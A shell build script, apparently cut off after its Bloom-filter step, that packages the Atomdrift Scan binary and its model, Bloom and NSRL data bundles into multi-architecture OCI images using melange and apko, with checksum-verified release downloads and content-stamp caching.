#!/bin/sh
# Build multi-arch or host-arch Atomdrift Scan OCI images using melange + apko.
#
# Packages /usr/bin/atomscan and each data bundle (models, bloom, nsrl, traits)
# as distinct-origin APKs so apko's `layering: origin` keeps them in separate,
# content-addressed OCI layers. Per-package content stamps skip rebuilding
# unchanged APKs across runs.
#
# Usage:
#   sh packaging/oci/build.sh --feed <oss|zero-day> --mode <multi|host> \
#       --out <output.tar> [--layout-dir <dir>] [--smoke]
set -eu

die() { echo "oci-build: $*" >&2; exit 1; }
log() { printf '==> %s\n' "$*"; }

FEED=""
MODE="multi"
OUT=""
LAYOUT_DIR=""
RUN_SMOKE=0

while [ "$#" -gt 0 ]; do
    case "$1" in
        --feed)       [ "$#" -ge 2 ] || die "--feed requires a value"; FEED=$2; shift 2 ;;
        --mode)       [ "$#" -ge 2 ] || die "--mode requires a value"; MODE=$2; shift 2 ;;
        --out)        [ "$#" -ge 2 ] || die "--out requires a value"; OUT=$2; shift 2 ;;
        --layout-dir) [ "$#" -ge 2 ] || die "--layout-dir requires a value"; LAYOUT_DIR=$2; shift 2 ;;
        --smoke)      RUN_SMOKE=1; shift ;;
        *)            die "unknown argument: $1" ;;
    esac
done

case "$FEED" in
    oss|zero-day) ;;
    *) die "--feed must be 'oss' or 'zero-day' (got '$FEED')" ;;
esac
case "$MODE" in
    multi|host) ;;
    *) die "--mode must be 'multi' or 'host' (got '$MODE')" ;;
esac
[ -n "$OUT" ] || die "--out is required"

SCRIPT_DIR=$(CDPATH='' cd -- "$(dirname -- "$0")" && pwd)
REPO_ROOT=$(CDPATH='' cd -- "$SCRIPT_DIR/../.." && pwd)
cd "$REPO_ROOT"

VERSION=$(awk -F'"' '/^version = /{print $2; exit}' Cargo.toml)
[ -n "$VERSION" ] || die "could not read version from Cargo.toml"
# The traits manifest is keyed by the version of the cleave engine, not of scan.
CLEAVE_VERSION=$(awk -F'"' '/^name = /{name=$2} /^version = / && name == "cleave" {print $2; exit}' Cargo.lock)
[ -n "$CLEAVE_VERSION" ] || die "could not read the cleave version from Cargo.lock"

OCI_BUILD_DIR=${OCI_BUILD_DIR:-$REPO_ROOT/build/oci}
case "$OCI_BUILD_DIR" in /*) ;; *) OCI_BUILD_DIR="$REPO_ROOT/$OCI_BUILD_DIR" ;; esac
OCI_SIGNING_KEY=${OCI_SIGNING_KEY:-$OCI_BUILD_DIR/melange.rsa}
OCI_RUST_PKG=${OCI_RUST_PKG:-rust}
OCI_FROM_SOURCE=${OCI_FROM_SOURCE:-0}
OCI_FETCH_RELEASE=${OCI_FETCH_RELEASE:-1}
OCI_RELEASE_BASE_URL=${OCI_RELEASE_BASE_URL:-https://github.com/atomdrift-project/scan/releases/download}

HOST_OS=$(uname -s)
HOST_ARCH=$(uname -m)
case "$HOST_ARCH" in
    x86_64|amd64)  WOLFI_HOST_ARCH=x86_64 ;;
    aarch64|arm64) WOLFI_HOST_ARCH=aarch64 ;;
    *) die "unsupported host architecture: $HOST_ARCH" ;;
esac

if [ -n "${OCI_ARCHS:-}" ]; then
    ARCHS=$OCI_ARCHS
elif [ "$MODE" = host ]; then
    ARCHS=$WOLFI_HOST_ARCH
else
    ARCHS="x86_64,aarch64"
fi

if [ -n "${MELANGE_RUNNER:-}" ]; then
    RUNNER=$MELANGE_RUNNER
elif [ "$HOST_OS" = Darwin ]; then
    RUNNER=docker
else
    RUNNER=bubblewrap
fi

if [ "$FEED" = oss ]; then
    OCI_TAG=${OCI_TAG:-oci.atomdrift.org/scan:$VERSION}
    TRAITS_LICENSE=Apache-2.0
else
    OCI_TAG=${OCI_TAG:-oci.atomdrift.org/scanz:$VERSION}
    TRAITS_LICENSE=LicenseRef-Proprietary
fi

command -v melange >/dev/null 2>&1 || die "melange not found on PATH"
command -v apko >/dev/null 2>&1 || die "apko not found on PATH"

docker_available() {
    case "$1" in
        unix://*)
            socket=${1#unix://}
            [ -S "$socket" ] && curl -fsS --max-time 5 --noproxy '*' --unix-socket "$socket" \
                http://localhost/_ping >/dev/null 2>&1
            ;;
        *)
            command -v docker >/dev/null 2>&1 \
                && docker --host "$1" info >/dev/null 2>&1
            ;;
    esac
}

lima_instance=atomscan-oci
lima_work=""

ensure_macos_docker() {
    [ -z "$lima_work" ] || return 0
    docker_host=${DOCKER_HOST:-}
    if { [ -z "$docker_host" ] || [ -n "${DOCKER_CONTEXT:-}" ]; } \
        && command -v docker >/dev/null 2>&1; then
        docker_host=$(docker context inspect --format '{{.Endpoints.docker.Host}}' 2>/dev/null || true)
    fi
    docker_host=${docker_host:-unix:///var/run/docker.sock}
    if docker_available "$docker_host"; then
        export DOCKER_HOST="$docker_host"
        return 0
    fi

    command -v limactl >/dev/null 2>&1 \
        || die "Docker daemon unavailable. Install Lima to use the macOS fallback, or set MELANGE_RUNNER."
    lima_share=$(getconf DARWIN_USER_TEMP_DIR)
    lima_share=$(CDPATH='' cd -- "$lima_share" && pwd -P)/atomscan-oci-lima
    mkdir -p "$lima_share"

    # The Docker runner bind-mounts paths using their absolute host names.
    # Share a dedicated workspace at the same path inside the VM.
    log "Docker daemon unavailable. Using Lima instance $lima_instance."
    if ! lima_dir=$(limactl list --format '{{.Dir}}' "$lima_instance" 2>/dev/null); then
        set -- --mount-only="$lima_share:w"
        if [ "$WOLFI_HOST_ARCH" = aarch64 ]; then
            set -- "$@" --rosetta
        fi
        limactl start --tty=false --name="$lima_instance" "$@" "$SCRIPT_DIR/lima.yaml"
        lima_dir=$(limactl list --format '{{.Dir}}' "$lima_instance")
    else
        limactl start --tty=false "$lima_instance"
    fi
    docker_host="unix://$lima_dir/sock/docker.sock"
    attempts=5
    until docker_available "$docker_host"; do
        [ "$attempts" -gt 0 ] || die "Lima Docker socket is unavailable at ${docker_host#unix://}"
        attempts=$((attempts - 1))
        sleep 1
    done
    export DOCKER_HOST="$docker_host"
    lima_work=$(mktemp -d "$lima_share/build.XXXXXXXX")
}

build_apk() {
    build_yaml=$1
    build_source=$2
    build_cache="$CACHE_DIR/melange"
    if [ "$HOST_OS" = Darwin ] && [ -z "${MELANGE_RUNNER:-}" ]; then
        ensure_macos_docker
        if [ -n "$lima_work" ]; then
            # Both the workspace and the input cache can be mounted in the guest.
            build_cache="$lima_share/cache"
        fi
    fi
    set -- build "$build_yaml" \
        --runner "$RUNNER" \
        --source-dir "$build_source" \
        --out-dir "$PKG_DIR" \
        --apk-cache-dir "$CACHE_DIR/apk" \
        --signing-key "$OCI_SIGNING_KEY" \
        --cache-dir "$build_cache"

    if [ -z "$lima_work" ]; then
        env -u SCAN_TOKEN melange "$@" --arch "$ARCHS"
        return
    fi

    # Keep concurrent Rust builds from competing for VM memory and avoid
    # Melange test workspaces racing over the shared source directory.
    build_ifs=$IFS
    IFS=,
    for build_arch in $ARCHS; do
        IFS=$build_ifs
        TMPDIR="$lima_work" env -u SCAN_TOKEN melange "$@" --arch "$build_arch"
    done
    IFS=$build_ifs
}

sha256_stdin() {
    if command -v sha256sum >/dev/null 2>&1; then
        sha256sum | awk '{print $1}'
    else
        shasum -a 256 | awk '{print $1}'
    fi
}

sha256_file() {
    if command -v sha256sum >/dev/null 2>&1; then
        sha256sum "$1" | awk '{print $1}'
    else
        shasum -a 256 "$1" | awk '{print $1}'
    fi
}

# Validate date string into a numeric APK version (YYYYMMDD), falling back to UTC today.
date_to_apk_ver() {
    cleaned=$(printf '%s' "${1:-}" | tr -cd '0-9')
    case "$cleaned" in
        [0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9]) printf '%s' "$cleaned" ;;
        *) date -u +%Y%m%d ;;
    esac
}

# Remove stale APKs for a package across selected archs before rebuilding.
# Matching `[0-9]*.apk` avoids colliding `atomscan` with `atomscan-models` etc.
prune_pkg_apks() {
    pkg=$1
    old_ifs=$IFS
    IFS=,
    for arch in $ARCHS; do
        rm -f "$PKG_DIR/$arch/${pkg}-"[0-9]*.apk
    done
    IFS=$old_ifs
}

# Verify expected APKs exist for all selected archs.
apks_present() {
    pkg=$1
    old_ifs=$IFS
    IFS=,
    for arch in $ARCHS; do
        found=0
        for f in "$PKG_DIR/$arch/${pkg}-"[0-9]*.apk; do
            if [ -f "$f" ]; then
                found=1
                break
            fi
        done
        if [ "$found" -eq 0 ]; then
            IFS=$old_ifs
            return 1
        fi
    done
    IFS=$old_ifs
    return 0
}

PKG_DIR="$OCI_BUILD_DIR/packages"
STAMP_DIR="$OCI_BUILD_DIR/stamps"
CACHE_DIR="$OCI_BUILD_DIR/cache"
DATA_DIR="$OCI_BUILD_DIR/data"
GEN_DIR="$OCI_BUILD_DIR/generated"
WORK_TMP=$(mktemp -d "${TMPDIR:-/tmp}/atomscan-oci.XXXXXXXX")
SMOKE_ROOTFS=""
cleanup() {
    if [ -n "$SMOKE_ROOTFS" ]; then
        chmod -R u+w "$SMOKE_ROOTFS" 2>/dev/null || true
        rm -rf "$SMOKE_ROOTFS"
    fi
    rm -rf "$WORK_TMP"
    if [ -n "$lima_work" ]; then
        rm -rf "$lima_work"
    fi
}
trap cleanup EXIT HUP INT TERM

mkdir -p "$PKG_DIR" "$STAMP_DIR" "$CACHE_DIR" "$DATA_DIR/xdg-data" "$DATA_DIR/xdg-cache" "$GEN_DIR" "$OCI_BUILD_DIR/tmp"

# --- Persistent melange signing key ------------------------------------------
# Reusing one signing key keeps rebuilt/unchanged APK digests deterministic.
if [ ! -f "$OCI_SIGNING_KEY" ] || [ ! -f "${OCI_SIGNING_KEY}.pub" ]; then
    log "Generating melange signing key at $OCI_SIGNING_KEY"
    mkdir -p "$(dirname "$OCI_SIGNING_KEY")"
    melange keygen "$OCI_SIGNING_KEY"
fi

# Verify a candidate Linux ELF binary matches <arch>, is a release build
# (no #[cfg(debug_assertions)] marker), and (on host arch) reports $VERSION.
verify_release_elf() {
    bin=$1
    want_arch=$2
    [ -f "$bin" ] && [ -r "$bin" ] || return 1
    python3 - "$bin" "$want_arch" <<'PY' || return 1
import struct, sys

path, want = sys.argv[1], sys.argv[2]
expected = {"x86_64": 62, "aarch64": 183}
if want not in expected:
    raise SystemExit(f"unsupported arch {want}")
with open(path, "rb") as fh:
    hdr = fh.read(20)
    if len(hdr) < 20 or hdr[:4] != b"\x7fELF" or hdr[4] != 2 or hdr[5] != 1:
        raise SystemExit(f"{path}: not a 64-bit little-endian Linux ELF binary")
    e_machine = struct.unpack_from("<H", hdr, 18)[0]
    if e_machine != expected[want]:
        raise SystemExit(f"{path}: ELF e_machine={e_machine}, expected {expected[want]} ({want})")
    fh.seek(0)
    if b"DEBUG binary" in fh.read():
        raise SystemExit(f"{path}: refusing debug binary (compiled with debug_assertions)")
PY
    if command -v readelf >/dev/null 2>&1; then
        if readelf -d "$bin" 2>/dev/null | grep -Fq "libbz2.so.1.0"; then
            echo "oci-build: rejecting $bin (links Arch-specific libbz2.so.1.0, unavailable in Wolfi)" >&2
            return 1
        fi
    fi
    if [ "$HOST_OS" = Linux ] && [ "$want_arch" = "$WOLFI_HOST_ARCH" ] && [ -x "$bin" ]; then
        bin_ver=$("$bin" --version 2>/dev/null || true)
        case "$bin_ver" in
            *"$VERSION"*) ;;
            *)
                echo "oci-build: rejecting $bin (version '$bin_ver' != '$VERSION')" >&2
                return 1
                ;;
        esac
    fi
    return 0
}

# Fetch and SHA-256 verify the official v$VERSION Linux release binary for <arch>.
fetch_release_bin() {
    arch=$1
    triple="${arch}-unknown-linux-gnu"
    asset="atomscan-${VERSION}-${triple}.tar.gz"
    rel_dir="$CACHE_DIR/releases/v${VERSION}"
    cached_bin="$rel_dir/${arch}/atomscan"
    if [ -x "$cached_bin" ] && verify_release_elf "$cached_bin" "$arch" >/dev/null 2>&1; then
        printf '%s' "$cached_bin"
        return 0
    fi
    [ "$OCI_FETCH_RELEASE" = 1 ] || return 1
    command -v curl >/dev/null 2>&1 || return 1

    mkdir -p "$rel_dir/$arch"
    sums_file="$rel_dir/SHA256SUMS"
    if [ ! -s "$sums_file" ]; then
        curl -fsSL "$OCI_RELEASE_BASE_URL/v${VERSION}/SHA256SUMS" -o "${sums_file}.tmp" 2>/dev/null \
            || { rm -f "${sums_file}.tmp"; return 1; }
        mv -f "${sums_file}.tmp" "$sums_file"
    fi
    want_sha=$(awk -v f="$asset" '$2 == f || $2 == "*" f { print $1; exit }' "$sums_file")
    [ -n "$want_sha" ] || return 1

    tarball="$rel_dir/$asset"
    if [ ! -f "$tarball" ] || [ "$(sha256_file "$tarball")" != "$want_sha" ]; then
        log "Fetching official v${VERSION} release binary ($asset)" >&2
        curl -fsSL "$OCI_RELEASE_BASE_URL/v${VERSION}/${asset}" -o "${tarball}.tmp" 2>/dev/null \
            || { rm -f "${tarball}.tmp"; return 1; }
        got_sha=$(sha256_file "${tarball}.tmp")
        if [ "$got_sha" != "$want_sha" ]; then
            rm -f "${tarball}.tmp"
            die "SHA256 mismatch for $asset (got $got_sha, expected $want_sha)"
        fi
        mv -f "${tarball}.tmp" "$tarball"
    fi
    ext_dir="$WORK_TMP/rel-$arch"
    mkdir -p "$ext_dir"
    tar -xzf "$tarball" -C "$ext_dir"
    found_bin=""
    for cand in "$ext_dir/atomscan" "$ext_dir"/*/atomscan; do
        if [ -f "$cand" ]; then
            found_bin=$cand
            break
        fi
    done
    [ -n "$found_bin" ] || return 1
    chmod 0755 "$found_bin"
    verify_release_elf "$found_bin" "$arch" || return 1
    cp "$found_bin" "${cached_bin}.tmp" && mv -f "${cached_bin}.tmp" "$cached_bin"
    printf '%s' "$cached_bin"
}

# Resolve a verified prebuilt release binary for <arch>:
#   1. Explicit OCI_BIN_X86_64 / OCI_BIN_AARCH64 (fails loudly if invalid/debug)
#   2. Verified official GitHub Release tarball for v$VERSION (PGO+LTO, Wolfi-compatible)
#   3. Local host-arch release build (out/atomscan, target/release-lto, target/release)
resolve_prebuilt_bin() {
    arch=$1
    explicit=""
    case "$arch" in
        x86_64)  explicit=${OCI_BIN_X86_64:-} ;;
        aarch64) explicit=${OCI_BIN_AARCH64:-} ;;
    esac
    if [ -n "$explicit" ]; then
        verify_release_elf "$explicit" "$arch" \
            || die "explicit binary for $arch ($explicit) failed release/ELF/version verification"
        printf '%s' "$explicit"
        return 0
    fi
    if fetch_release_bin "$arch"; then
        return 0
    fi
    if [ "$HOST_OS" = Linux ] && [ "$arch" = "$WOLFI_HOST_ARCH" ]; then
        for cand in "$REPO_ROOT/out/atomscan" "$REPO_ROOT/target/release-lto/atomscan" "$REPO_ROOT/target/release/atomscan"; do
            if [ -x "$cand" ] && verify_release_elf "$cand" "$arch" 2>/dev/null; then
                printf '%s' "$cand"
                return 0
            fi
        done
    fi
    return 1
}

# --- 1. Build atomscan binary APK (only when binary/source/spec changed) -----
prebuilt_ok=0
prebuilt_stage="$WORK_TMP/atomscan-prebuilt"
prebuilt_hashes=""
if [ "$OCI_FROM_SOURCE" != 1 ]; then
    prebuilt_ok=1
    old_ifs=$IFS
    IFS=,
    for arch in $ARCHS; do
        if resolved=$(resolve_prebuilt_bin "$arch"); then
            mkdir -p "$prebuilt_stage/bin/$arch"
            cp "$resolved" "$prebuilt_stage/bin/$arch/atomscan"
            chmod 0755 "$prebuilt_stage/bin/$arch/atomscan"
            prebuilt_hashes="${prebuilt_hashes}${arch}=$(sha256_file "$resolved")
"
            log "Using verified release binary for $arch: $resolved"
        else
            prebuilt_ok=0
            break
        fi
    done
    IFS=$old_ifs
fi

if [ "$prebuilt_ok" -eq 1 ]; then
    cp "$REPO_ROOT/LICENSE" "$prebuilt_stage/LICENSE"
    spec_sha=$(sha256_file "$SCRIPT_DIR/atomscan-prebuilt.melange.yaml.in")
    atomscan_stamp=$(printf 'mode=prebuilt\nver=%s\narchs=%s\nspec=%s\n%s' \
        "$VERSION" "$ARCHS" "$spec_sha" "$prebuilt_hashes" | sha256_stdin)
    if [ ! -f "$STAMP_DIR/atomscan.stamp" ] \
        || [ "$(cat "$STAMP_DIR/atomscan.stamp" 2>/dev/null || true)" != "$atomscan_stamp" ] \
        || ! apks_present atomscan; then
        log "Packaging prebuilt release atomscan $VERSION APK ($ARCHS) via melange ($RUNNER)"
        atomscan_yaml="$GEN_DIR/atomscan.melange.yaml"
        sed "s|@VERSION@|$VERSION|g" "$SCRIPT_DIR/atomscan-prebuilt.melange.yaml.in" >"$atomscan_yaml"
        prune_pkg_apks atomscan
        build_apk "$atomscan_yaml" "$prebuilt_stage"
        printf '%s\n' "$atomscan_stamp" >"$STAMP_DIR/atomscan.stamp"
    else
        log "Reusing cached atomscan $VERSION APK ($ARCHS)"
    fi
else
    git_head=$(git rev-parse HEAD 2>/dev/null || echo nogit)
    git_dirty=$(git status --porcelain 2>/dev/null | sha256_stdin)
    lock_sha=$(sha256_file Cargo.lock)
    spec_sha=$(sha256_file "$SCRIPT_DIR/atomscan.melange.yaml.in")
    atomscan_stamp=$(printf 'mode=source\nver=%s\nrust=%s\narchs=%s\nhead=%s\ndirty=%s\nlock=%s\nspec=%s\n' \
        "$VERSION" "$OCI_RUST_PKG" "$ARCHS" "$git_head" "$git_dirty" "$lock_sha" "$spec_sha" | sha256_stdin)

    if [ ! -f "$STAMP_DIR/atomscan.stamp" ] \
        || [ "$(cat "$STAMP_DIR/atomscan.stamp" 2>/dev/null || true)" != "$atomscan_stamp" ] \
        || ! apks_present atomscan; then
        log "Building atomscan $VERSION APK from source ($ARCHS) via melange ($RUNNER)"
        src_stage="$WORK_TMP/atomscan-src"
        mkdir -p "$src_stage"
        if [ -n "$(git status --porcelain 2>/dev/null || true)" ]; then
            git ls-files -z --cached --others --exclude-standard >"$WORK_TMP/src-files"
            tar --null -T "$WORK_TMP/src-files" -cf - | tar -C "$src_stage" -xf -
        else
            git archive --format=tar HEAD | tar -C "$src_stage" -xf -
        fi

        atomscan_yaml="$GEN_DIR/atomscan.melange.yaml"
        sed \
            -e "s|@VERSION@|$VERSION|g" \
            -e "s|@RUST_PKG@|$OCI_RUST_PKG|g" \
            "$SCRIPT_DIR/atomscan.melange.yaml.in" >"$atomscan_yaml"

        prune_pkg_apks atomscan
        build_apk "$atomscan_yaml" "$src_stage"
        printf '%s\n' "$atomscan_stamp" >"$STAMP_DIR/atomscan.stamp"
    else
        log "Reusing cached atomscan $VERSION APK ($ARCHS)"
    fi
fi

# --- 2. Resolve host atomscan binary matching $VERSION to stage data ---------
HOST_ATOMSCAN=""
if [ -n "${OCI_ATOMSCAN_BIN:-}" ]; then
    HOST_ATOMSCAN=$OCI_ATOMSCAN_BIN
elif [ "$prebuilt_ok" -eq 1 ] && [ "$HOST_OS" = Linux ] && [ -x "$prebuilt_stage/bin/$WOLFI_HOST_ARCH/atomscan" ]; then
    if "$prebuilt_stage/bin/$WOLFI_HOST_ARCH/atomscan" --version >/dev/null 2>&1; then
        HOST_ATOMSCAN="$prebuilt_stage/bin/$WOLFI_HOST_ARCH/atomscan"
    fi
elif [ "$HOST_OS" = Linux ]; then
    # Prefer the exact binary just built inside the host-arch APK when host glibc supports it.
    for apk in "$PKG_DIR/$WOLFI_HOST_ARCH/atomscan-${VERSION}-"*.apk; do
        if [ -f "$apk" ]; then
            apk_extract="$WORK_TMP/host-bin"
            mkdir -p "$apk_extract"
            if tar -xzf "$apk" -C "$apk_extract" usr/bin/atomscan 2>/dev/null \
                && [ -x "$apk_extract/usr/bin/atomscan" ] \
                && "$apk_extract/usr/bin/atomscan" --version >/dev/null 2>&1; then
                HOST_ATOMSCAN="$apk_extract/usr/bin/atomscan"
            fi
            break
        fi
    done
fi

if [ -z "$HOST_ATOMSCAN" ]; then
    for cand in "$REPO_ROOT/out/atomscan" "$REPO_ROOT/target/release-lto/atomscan" "$REPO_ROOT/target/release/atomscan"; do
        if [ -x "$cand" ] && "$cand" --version 2>/dev/null | grep -Fq "$VERSION"; then
            HOST_ATOMSCAN=$cand
            break
        fi
    done
fi

if [ -z "$HOST_ATOMSCAN" ]; then
    log "Building host atomscan ($VERSION) to run 'rules update'"
    env -u MAKEFLAGS -u MAKELEVEL -u MFLAGS make -C "$REPO_ROOT" release
    HOST_ATOMSCAN="$REPO_ROOT/out/atomscan"
fi

got_ver=$("$HOST_ATOMSCAN" --version 2>/dev/null || true)
case "$got_ver" in
    *"$VERSION"*) ;;
    *) die "host atomscan ($HOST_ATOMSCAN) reported '$got_ver', expected version $VERSION" ;;
esac

# --- 3. Refresh rules/models/bloom/nsrl via atomscan rules update ------------
# One persistent XDG_DATA_HOME shares models/bloom/nsrl across feeds while
# keeping cleave/traits/<feed> isolated per feed.
empty_home="$WORK_TMP/empty-home"
mkdir -p "$empty_home"
if [ "$HOST_OS" = Darwin ]; then
    # macOS uses Library paths under HOME instead of XDG for application data.
    mkdir -p "$empty_home/Library"
    ln -s "$DATA_DIR/xdg-data" "$empty_home/Library/Application Support"
    ln -s "$DATA_DIR/xdg-cache" "$empty_home/Library/Caches"
fi

MODELS_SRC="$DATA_DIR/xdg-data/atomdrift/scan/models/azoth"
BLOOM_SRC="$DATA_DIR/xdg-data/atomdrift/scan/bloom"
NSRL_SRC="$DATA_DIR/xdg-data/atomdrift/scan/nsrl-modern"
TRAITS_SRC="$DATA_DIR/xdg-data/atomdrift/cleave/rules-$FEED"

if [ -n "${OCI_TRAITS_DIST:-}" ]; then
    # Pulsar already built and verified the traits manifest + packs locally:
    # refresh public models/bloom/NSRL via the anonymous OSS feed, then stage
    # rules-$FEED straight from $OCI_TRAITS_DIST/versions.toml with no token.
    log "Refreshing public models, bloom, and NSRL via $HOST_ATOMSCAN"
    env \
        HOME="$empty_home" \
        XDG_DATA_HOME="$DATA_DIR/xdg-data" \
        XDG_CACHE_HOME="$DATA_DIR/xdg-cache" \
        SCAN_FEED=oss \
        SCAN_NO_UPDATE_CHECK=1 \
        "$HOST_ATOMSCAN" --feed oss rules update

    log "Staging $FEED traits locally from $OCI_TRAITS_DIST"
    probe_file="$WORK_TMP/traits-probe.sh"
    printf '#!/bin/sh\necho ok\n' >"$probe_file"
    python3 - "$OCI_TRAITS_DIST" "$TRAITS_SRC" "$CLEAVE_VERSION" "$FEED" "$HOST_ATOMSCAN" "$empty_home" "$DATA_DIR" "$probe_file" <<'PY'
import hashlib, os, pathlib, shutil, subprocess, sys, tomllib

dist = pathlib.Path(sys.argv[1])
dest = pathlib.Path(sys.argv[2])
version = sys.argv[3]  # cleave
feed = sys.argv[4]
atomscan = sys.argv[5]
empty_home = sys.argv[6]
data_dir = sys.argv[7]
probe_file = sys.argv[8]

manifest_path = dist / "versions.toml"
if not manifest_path.is_file():
    raise SystemExit(f"oci-build: OCI_TRAITS_DIST missing {manifest_path}")

manifest = tomllib.loads(manifest_path.read_text())
stable = manifest.get("stable") or {}
# As cleave resolves it: this engine's own pointer, else `latest`.
if version in stable:
    art_key = stable[version]
    source_label = f"stable:{version}"
else:
    art_key = manifest.get("latest")
    source_label = "latest"

artifacts = manifest.get("artifacts") or {}
art = artifacts.get(art_key)
if not isinstance(art, dict):
    raise SystemExit(f"oci-build: artifact {art_key!r} not found in {manifest_path}")

commit = art["commit"]
date = art["date"]

def resolve_rel(rel):
    # Pulsar writes dist/versions.toml with artifactPrefix "traits/", while
    # files live directly in dist/ or under dist/traits/.
    cand = dist / rel
    if cand.is_file():
        return cand
    base = dist / pathlib.PurePosixPath(rel).name
    if base.is_file():
        return base
    raise SystemExit(f"oci-build: missing traits pack {rel} under {dist}")

def check_sha(path, want):
    if not want:
        return
    h = hashlib.sha256()
    with path.open("rb") as fh:
        for chunk in iter(lambda: fh.read(1 << 20), b""):
            h.update(chunk)
    got = h.hexdigest()
    if got != want:
        raise SystemExit(f"oci-build: sha256 mismatch for {path}: got {got}, want {want}")

sidecar = (
    f'commit = "{commit}"\n'
    f'date = "{date}"\n'
    f'source = "{source_label}"\n'
    f'version = "{version}"\n'
)

def install_pack(pack_path, target_name):
    if dest.exists():
        shutil.rmtree(dest)
    dest.mkdir(parents=True, exist_ok=True)
    shutil.copy2(pack_path, dest / target_name)
    (dest / ".cleave-rules.toml").write_text(sidecar)

probe_env = {
    "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
    "HOME": empty_home,
    "XDG_DATA_HOME": f"{data_dir}/xdg-data",
    "XDG_CACHE_HOME": f"{data_dir}/xdg-cache",
    "SCAN_FEED": feed,
    "SCAN_NO_UPDATE_CHECK": "1",
}

compiled_list = sorted(art.get("compiled") or [], key=lambda c: c.get("version", 0), reverse=True)
installed = False
for c in compiled_list:
    pack = resolve_rel(c["file"])
    check_sha(pack, c.get("sha256", ""))
    install_pack(pack, "rules.compiled")
    rc = subprocess.run(
        [atomscan, "--offline", "--feed", feed, probe_file],
        env=probe_env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    ).returncode
    if rc == 0:
        print(f"  staged compiled traits ({pack.name}, commit={commit[:10]}, date={date})")
        installed = True
        break

if not installed:
    src_rel = art.get("source")
    if not src_rel:
        raise SystemExit(f"oci-build: no compatible compiled or source pack for {art_key} in {manifest_path}")
    src_pack = resolve_rel(src_rel)
    check_sha(src_pack, art.get("source_sha256", ""))
    install_pack(src_pack, "rules.source")
    print(f"  staged source traits ({src_pack.name}, commit={commit[:10]}, date={date})")
PY
else
    log "Refreshing $FEED rules, models, bloom, and NSRL via $HOST_ATOMSCAN"
    if [ "$FEED" = zero-day ] && [ -z "${SCAN_TOKEN:-}" ]; then
        die "SCAN_TOKEN must be set to stage the zero-day feed (or set OCI_TRAITS_DIST)"
    fi

    env \
        HOME="$empty_home" \
        XDG_DATA_HOME="$DATA_DIR/xdg-data" \
        XDG_CACHE_HOME="$DATA_DIR/xdg-cache" \
        SCAN_FEED="$FEED" \
        SCAN_NO_UPDATE_CHECK=1 \
        SCAN_TOKEN="${SCAN_TOKEN:-}" \
        "$HOST_ATOMSCAN" --feed "$FEED" rules update
fi

# Scrub token immediately so it can never reach melange, apko, or packaged files.
unset SCAN_TOKEN

[ -f "$MODELS_SRC/.scan-models.toml" ] || die "models not installed at $MODELS_SRC"
[ -f "$BLOOM_SRC/bloom.toml" ] || die "bloom filters not installed at $BLOOM_SRC"
[ -f "$NSRL_SRC/bloom.toml" ] || die "NSRL filters not installed at $NSRL_SRC"
[ -f "$TRAITS_SRC/.cleave-rules.toml" ] || die "$FEED traits not installed at $TRAITS_SRC"
if [ ! -f "$TRAITS_SRC/rules.compiled" ] && [ ! -f "$TRAITS_SRC/rules.source" ]; then
    die "$FEED traits missing rules.compiled and rules.source in $TRAITS_SRC"
fi

# --- 4. Build individual data APKs (only when each bundle changed) -----------
data_spec_sha=$(sha256_file "$SCRIPT_DIR/data.melange.yaml.in")

build_data_apk() {
    pkg_name=$1
    pkg_ver=$2
    pkg_desc=$3
    pkg_license=$4
    stamp_val=$5
    stage_dir=$6

    if [ -f "$STAMP_DIR/${pkg_name}.stamp" ] \
        && [ "$(cat "$STAMP_DIR/${pkg_name}.stamp" 2>/dev/null || true)" = "$stamp_val" ] \
        && apks_present "$pkg_name"; then
        log "Reusing cached $pkg_name APK ($pkg_ver)"
        return 0
    fi

    log "Building $pkg_name $pkg_ver APK ($ARCHS)"
    pkg_yaml="$GEN_DIR/${pkg_name}.melange.yaml"
    sed \
        -e "s|@PKG_NAME@|$pkg_name|g" \
        -e "s|@PKG_VERSION@|$pkg_ver|g" \
        -e "s|@PKG_DESC@|$pkg_desc|g" \
        -e "s|@PKG_LICENSE@|$pkg_license|g" \
        "$SCRIPT_DIR/data.melange.yaml.in" >"$pkg_yaml"

    prune_pkg_apks "$pkg_name"
    build_apk "$pkg_yaml" "$stage_dir"
    printf '%s\n' "$stamp_val" >"$STAMP_DIR/${pkg_name}.stamp"
}

# Copy clean bundle directory excluding lockfiles and abandoned staging dirs.
copy_bundle_dir() {
    src=$1
    dest=$2
    mkdir -p "$dest"
    (cd "$src" && tar --exclude='.*.lock' --exclude='.*.staging-*' --exclude='.git' -cf - .) \
        | tar -C "$dest" -xf -
}

# 4a. Models
models_date=$(awk -F'"' '/^date[ \t]*=/{print $2; exit}' "$MODELS_SRC/.scan-models.toml")
models_ver=$(date_to_apk_ver "$models_date")
models_stamp=$(printf 'archs=%s\nspec=%s\nmeta=%s\n' \
    "$ARCHS" "$data_spec_sha" "$(sha256_file "$MODELS_SRC/.scan-models.toml")" | sha256_stdin)
models_stage="$WORK_TMP/stage-models"
if [ ! -f "$STAMP_DIR/atomscan-models.stamp" ] \
    || [ "$(cat "$STAMP_DIR/atomscan-models.stamp" 2>/dev/null || true)" != "$models_stamp" ] \
    || ! apks_present atomscan-models; then
    copy_bundle_dir "$MODELS_SRC" "$models_stage/rootfs/var/lib/atomdrift/atomdrift/scan/models/azoth"
fi
build_data_apk \
    "atomscan-models" \
    "$models_ver" \
    "Azoth ONNX model ensemble for Atomdrift Scan" \
    "Apache-2.0" \
    "$models_stamp" \
    "$models_stage"

# 4b. Bloom filters
bloom_date=$(awk -F'"' '/^built[ \t]*=/{print $2; exit}' "$BLOOM_SRC/bloom.toml")
bloom_ver=$(date_to_apk_ver "$bloom_date")
bloom_stamp=$(printf 'archs=%s\nspec=%s\nmanifest=%s\n' \
    "$ARCHS" "$data_spec_sha" "$(sha256_file "$BLOOM_SRC/bloom.toml")" | sha256_stdin)
bloom_stage="$WORK_TMP/stage-bloom"
if [ ! -f "$STAMP_DIR/atomscan-bloom.stamp" ] \
    || [ "$(cat "$STAMP_DIR/atomscan-bloom.stamp" 2>/dev/null || true)" != "$bloom_stamp" ] \
    || ! apks_present atomscan-bloom; then
    copy_bundle_dir "$BLOOM_SRC" "$bloom_stage/rootfs/var/lib/atomdrift/atomdrift/scan/bloom"
fi
build_data_apk \
    "atomscan-bloom" \
    "$bloom_ver" \
    "Known-good and known-bad Bloom filters for Atomdrift Scan" \
    "Apache-2.0" \
    "$bloom_stamp" \
    "$bloom_stage"

